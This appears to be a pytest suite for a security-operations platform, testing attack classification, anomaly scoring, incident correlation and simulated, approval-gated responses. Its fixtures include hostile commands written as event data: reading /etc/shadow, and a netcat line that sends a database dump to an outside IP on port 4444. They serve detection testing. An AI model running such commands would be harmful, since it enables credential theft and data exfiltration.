import pytest
import asyncio
from httpx import AsyncClient, ASGITransport
import numpy as np

from backend.app.main import app
from backend.app.core.database import db_manager, get_db
from backend.app.core.security import verify_password, get_password_hash, create_access_token
from backend.app.ml.predict import ml_service
from backend.app.ml.feature_engineering import extract_features_from_event, FEATURE_COLUMNS
from backend.app.rag.retriever import rag_retriever
from backend.app.correlation.engine import correlation_engine
from backend.app.correlation.risk_scorer import calculate_incident_risk_score
from backend.app.simulator.policy import policy_engine
from backend.app.simulator.simulator import response_simulator
from backend.app.services.ai_service import ai_service
from backend.app.services.report_service import report_service
from backend.app.agents.investigator import investigator_agent

@pytest.fixture(autouse=True)
async def setup_test_db():
    await db_manager.connect()

@pytest.mark.asyncio
async def test_01_health_and_root():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        r = await ac.get("/health")
        assert r.status_code == 200
        data = r.json()
        assert data["status"] == "HEALTHY"
        assert data["ml_engine"] == "ACTIVE"

        r_root = await ac.get("/")
        assert r_root.status_code == 200
        assert r_root.json()["simulation_mode"] is True
        assert "Actual Infrastructure Not Modified" in r_root.json()["disclaimer"]

@pytest.mark.asyncio
async def test_02_authentication_and_protection():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        # 1. Test Valid Login
        login_res = await ac.post("/api/auth/login", json={
            "email": "analyst@cyberguard.ai",
            "password": "CyberGuard2026!"
        })
        assert login_res.status_code == 200, f"Login failed: {login_res.text}"
        body = login_res.json()
        assert "access_token" in body
        assert body["token_type"] == "bearer"
        assert body["user"]["email"] == "analyst@cyberguard.ai"
        token = body["access_token"]

        # 2. Test Invalid Login
        bad_res = await ac.post("/api/auth/login", json={
            "email": "analyst@cyberguard.ai",
            "password": "WrongPassword123!"
        })
        assert bad_res.status_code == 401

        # 3. Test Unknown User
        unknown_res = await ac.post("/api/auth/login", json={
            "email": "nonexistent@cyberguard.ai",
            "password": "AnyPassword"
        })
        assert unknown_res.status_code == 401

@pytest.mark.asyncio
async def test_03_random_forest_predictions():
    # Test Normal Event
    normal_evt = {
        "event_type": "DNS Query",
        "username": "sarah_m",
        "source_ip": "10.0.1.25",
        "destination_ip": "10.0.1.1",
        "device": "workstation-01",
        "bytes_transferred": 256,
        "status": "Success",
        "timestamp": "2026-09-29T14:00:00Z"
    }
    res_norm = ml_service.predict_event(normal_evt)
    assert res_norm["service_status"] == "ACTIVE"
    assert res_norm["attack_type"] == "Normal"
    assert res_norm["confidence"] >= 0.8
    assert res_norm["is_suspicious"] is False

    # Test Brute Force Event with prior failures
    brute_evt = {
        "event_type": "Failed Login",
        "username": "admin_ops",
        "source_ip": "198.51.100.12",
        "destination_ip": "10.0.4.15",
        "device": "auth-gateway-01",
        "status": "Failure",
        "failed_attempts_count": 20,
        "bytes_transferred": 1280,
        "timestamp": "2026-09-29T14:05:00Z"
    }
    history = [brute_evt] * 10
    res_brute = ml_service.predict_event(brute_evt, history=history)
    assert res_brute["is_suspicious"] is True
    assert res_brute["attack_type"] in ["Brute Force", "Behavioral Anomaly"]

    # Test Data Exfiltration
    exfil_evt = {
        "event_type": "Large Data Transfer",
        "username": "user01",
        "source_ip": "10.0.4.15",
        "destination_ip": "198.51.100.42",
        "device": "endpoint-03",
        "bytes_transferred": 82450000,
        "port": 4444,
        "status": "Success",
        "timestamp": "2026-09-29T14:10:00Z"
    }
    res_exfil = ml_service.predict_event(exfil_evt)
    assert res_exfil["is_suspicious"] is True
    assert res_exfil["attack_type"] == "Data Exfiltration"

    # Test Privilege Escalation
    priv_evt = {
        "event_type": "Privileged Activity",
        "username": "user01",
        "source_ip": "10.0.4.15",
        "destination_ip": "10.0.4.15",
        "device": "endpoint-03",
        "command": "sudo cat /etc/shadow && whoami /priv",
        "process_name": "sudo",
        "bytes_transferred": 12000,
        "status": "Success",
        "timestamp": "2026-09-29T14:08:00Z"
    }
    res_priv = ml_service.predict_event(priv_evt)
    assert res_priv["is_suspicious"] is True
    assert res_priv["attack_type"] == "Privilege Escalation"

@pytest.mark.asyncio
async def test_04_isolation_forest_anomalies():
    # Normal event score
    normal_evt = {
        "event_type": "File Synchronization",
        "username": "backup_service",
        "source_ip": "10.0.1.55",
        "destination_ip": "10.0.5.20",
        "device": "backup-node-01",
        "bytes_transferred": 5000,
        "status": "Success",
        "timestamp": "2026-09-29T12:00:00Z"
    }
    res_norm = ml_service.predict_event(normal_evt)
    assert res_norm["is_anomaly"] is False
    assert res_norm["anomaly_score"] < 0.65

    # Anomalous high-volume off-hours transfer
    anomaly_evt = {
        "event_type": "High-Volume Data Transfer",
        "username": "db_admin",
        "source_ip": "10.0.4.50",
        "destination_ip": "203.0.113.88",
        "device": "server-db01",
        "port": 4444,
        "bytes_transferred": 95000000,
        "command": "nc -w 3 203.0.113.88 4444 < dump.sql",
        "status": "Success",
        "timestamp": "2026-09-29T03:30:00Z" # 3:30 AM off-hours
    }
    res_anom = ml_service.predict_event(anomaly_evt)
    assert res_anom["is_anomaly"] is True
    assert res_anom["anomaly_score"] > 0.5

@pytest.mark.asyncio
async def test_05_rag_semantic_retrieval():
    # Query 1: Authentication & Brute Force
    q1 = "Why is repeated authentication failure followed by successful login suspicious?"
    results_1 = rag_retriever.search(q1, top_k=3)
    assert len(results_1) > 0
    assert any("authentication" in r["source"].lower() or "mitre" in r["source"].lower() for r in results_1)
    for r in results_1:
        assert "score" in r
        assert "text" in r
        assert "source" in r

    # Query 2: Containment & Endpoint Isolation Policy
    q2 = "What is the policy for endpoint network isolation on critical infrastructure?"
    results_2 = rag_retriever.search(q2, top_k=3)
    assert len(results_2) > 0
    assert any("response_policies" in r["source"].lower() or "playbooks" in r["source"].lower() for r in results_2)

    # Query 3: Data Exfiltration
    q3 = "How does data exfiltration over C2 channel happen?"
    results_3 = rag_retriever.search(q3, top_k=3)
    assert len(results_3) > 0
    assert any("exfiltration" in r["source"].lower() or "mitre" in r["source"].lower() for r in results_3)

@pytest.mark.asyncio
async def test_06_incident_correlation_and_risk_scoring():
    # Test Correlation Clustering
    cluster_events = [
        {"id": "E1", "event_type": "Failed Login", "status": "Failure", "source_ip": "198.51.100.42", "username": "user01", "device": "endpoint-03", "timestamp": "2026-09-29T10:00:00Z"},
        {"id": "E2", "event_type": "Successful Login", "status": "Success", "source_ip": "198.51.100.42", "username": "user01", "device": "endpoint-03", "timestamp": "2026-09-29T10:03:00Z"},
        {"id": "E3", "event_type": "Privileged Activity", "command": "sudo cat /etc/shadow", "device": "endpoint-03", "status": "Success", "timestamp": "2026-09-29T10:05:00Z"},
        {"id": "E4", "event_type": "Large Data Transfer", "bytes_transferred": 80000000, "destination_ip": "198.51.100.42", "device": "endpoint-03", "status": "Success", "timestamp": "2026-09-29T10:07:00Z"}
    ]
    cluster_alerts = [
        {"id": "A1", "alert_id": "ALT-1", "attack_type": "Brute Force", "confidence": 0.94},
        {"id": "A2", "alert_id": "ALT-2", "attack_type": "Privilege Escalation", "confidence": 0.91},
        {"id": "A3", "alert_id": "ALT-3", "attack_type": "Data Exfiltration", "confidence": 0.95}
    ]

    correlated = correlation_engine.correlate_cluster(cluster_events, cluster_alerts, incident_code="CG-TEST-1")
    assert correlated["incident_id"] == "CG-TEST-1"
    assert correlated["risk_score"] >= 70
    assert correlated["severity"] in ["High", "Critical"]
    assert len(correlated["attack_chain"]) >= 3
    assert len(correlated["timeline"]) == 4

    # Test Unrelated Events are NOT unified into multi-stage attack
    unrelated_events = [
        {"id": "U1", "event_type": "DNS Query", "status": "Success", "source_ip": "10.0.1.10", "username": "sarah", "device": "workstation-01", "timestamp": "2026-09-29T08:00:00Z"}
    ]
    unrelated_alerts = []
    unrelated_inc = correlation_engine.correlate_cluster(unrelated_events, unrelated_alerts, incident_code="CG-NORM-1")
    assert unrelated_inc["risk_score"] <= 40
    assert len(unrelated_inc["attack_chain"]) == 0

@pytest.mark.asyncio
async def test_07_policy_engine_and_simulator_sandbox():
    # Case A: Low-Risk Recommendation -> Auto-allowed, No Approval
    val_a = policy_engine.validate_action(action="INCREASE_MONITORING", target="workstation-01", risk_score=40)
    assert val_a["allowed"] is True
    assert val_a["requires_approval"] is False

    # Case B: High-Impact Recommendation -> Requires Approval
    val_b = policy_engine.validate_action(action="ISOLATE_ENDPOINT", target="server-02", risk_score=85)
    assert val_b["allowed"] is True
    assert val_b["requires_approval"] is True
    assert val_b["impact_level"] == "CRITICAL"

    # Case C: Unsupported Action -> Rejected
    val_c = policy_engine.validate_action(action="UNRESTRICTED_PORT_NUKE", target="server-02", risk_score=85)
    assert val_c["allowed"] is False

    # Test Simulator Execution: Approval Required but NOT approved -> Blocked / Pending
    sim_blocked = await response_simulator.simulate_response(
        incident_id="CG-1021",
        action="ISOLATE_ENDPOINT",
        target="server-02",
        approved=False
    )
    assert sim_blocked["status"] == "PENDING_APPROVAL"
    assert sim_blocked["actual_infrastructure_modified"] is False

    # Test Simulator Execution: Approved -> SIMULATED_SUCCESS
    sim_ok = await response_simulator.simulate_response(
        incident_id="CG-1021",
        action="ISOLATE_ENDPOINT",
        target="endpoint-03",
        approved=True,
        analyst_notes="Authorized simulated isolation"
    )
    assert sim_ok["status"] == "SIMULATED_SUCCESS"
    assert sim_ok["actual_infrastructure_modified"] is False
    assert "Simulation Only — Actual Infrastructure Not Modified" in sim_ok["message"]

    # Test other 4 simulated actions
    for act, tgt in [
        ("REVOKE_SESSION", "user01"),
        ("BLOCK_SOURCE", "198.51.100.42"),
        ("INCREASE_MONITORING", "Subnet 10.0.4.0/24"),
        ("ESCALATE_INCIDENT", "CG-1021")
    ]:
        res_act = await response_simulator.simulate_response(
            incident_id="CG-1021",
            action=act,
            target=tgt,
            approved=True
        )
        assert res_act["status"] == "SIMULATED_SUCCESS"
        assert res_act["actual_infrastructure_modified"] is False

@pytest.mark.asyncio
async def test_08_agentic_investigator_and_grounding():
    # Test Agentic Investigation on CG-1021
    res = await investigator_agent.investigate_incident("CG-1021", query="Why was this incident classified as high risk?")
    assert res["status"] == "SUCCESS"
    inv = res["result"]
    
    # Verify tool execution trace
    assert "tool_executions" in inv
    assert len(inv["tool_executions"]) >= 5
    tool_names = [t["tool_name"] for t in inv["tool_executions"]]
    assert "get_incident" in tool_names
    assert "get_related_events" in tool_names
    assert "get_asset_info" in tool_names
    assert "search_knowledge" in tool_names
    assert "ai_synthesis_engine" in tool_names

    # Verify Grounding
    assert len(inv["evidence"]) >= 4
    assert len(inv["possible_attack_behaviors"]) >= 3
    assert len(inv["recommendations"]) >= 3
    assert len(inv["uncertainty"]) >= 1

    # Verify no fake IPs in evidence
    evidence_str = " ".join(inv["evidence"])
    assert "198.51.100.42" in evidence_str
    assert "endpoint-03" in evidence_str

@pytest.mark.asyncio
async def test_09_all_api_endpoints():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        # Dashboard stats
        r_dash = await ac.get("/api/dashboard/stats")
        assert r_dash.status_code == 200
        assert r_dash.json()["total_events"] > 0
        assert r_dash.json()["active_incidents"] > 0

        # Events list & filter
        r_events = await ac.get("/api/events?limit=10")
        assert r_events.status_code == 200
        assert len(r_events.json()) > 0

        # Ingest new event via API
        r_ingest = await ac.post("/api/events", json={
            "timestamp": "2026-09-29T15:00:00Z",
            "source_ip": "198.51.100.77",
            "destination_ip": "10.0.4.15",
            "username": "attacker_probe",
            "device": "auth-gateway-01",
            "event_type": "Failed Login",
            "status": "Failure",
            "severity": "High",
            "bytes_transferred": 1100,
            "failed_attempts_count": 8
        })
        assert r_ingest.status_code == 200
        ingested_data = r_ingest.json()
        assert ingested_data["is_anomaly"] is not None
        assert ingested_data["predicted_attack_type"] is not None

        # Alerts list & detail
        r_alerts = await ac.get("/api/alerts")
        assert r_alerts.status_code == 200
        alerts = r_alerts.json()
        assert len(alerts) > 0
        first_alert_id = alerts[0]["alert_id"]
        r_alert_det = await ac.get(f"/api/alerts/{first_alert_id}")
        assert r_alert_det.status_code == 200

        # Incidents list & detail (CG-1021)
        r_inc = await ac.get("/api/incidents")
        assert r_inc.status_code == 200
        r_1021 = await ac.get("/api/incidents/CG-1021")
        assert r_1021.status_code == 200
        assert r_1021.json()["incident_id"] == "CG-1021"
        assert r_1021.json()["risk_score"] >= 80

        # RAG Search endpoint
        r_rag = await ac.post("/api/rag/search", json={
            "query": "How to handle credential compromise and data exfiltration",
            "top_k": 3
        })
        assert r_rag.status_code == 200
        assert len(r_rag.json()["results"]) > 0

        # Response Validate endpoint
        r_val = await ac.post("/api/response/validate", json={
            "incident_id": "CG-1021",
            "action": "ISOLATE_ENDPOINT",
            "target": "server-02",
            "risk_score": 88
        })
        assert r_val.status_code == 200
        assert r_val.json()["requires_approval"] is True

        # Response Simulate endpoint
        r_sim = await ac.post("/api/response/simulate", json={
            "incident_id": "CG-1021",
            "action": "BLOCK_SOURCE",
            "target": "198.51.100.42",
            "approved": True
        })
        assert r_sim.status_code == 200
        assert r_sim.json()["status"] == "SIMULATED_SUCCESS"
        assert r_sim.json()["actual_infrastructure_modified"] is False

        # Audit log list
        r_audit = await ac.get("/api/audit")
        assert r_audit.status_code == 200
        assert len(r_audit.json()) > 0

        # Incident Report endpoint
        r_rep = await ac.get("/api/reports/CG-1021")
        assert r_rep.status_code == 200
        rep_data = r_rep.json()
        assert rep_data["incident_id"] == "CG-1021"
        assert "executive_summary" in rep_data
        assert len(rep_data["timeline"]) > 0
        assert "disclaimer" in rep_data
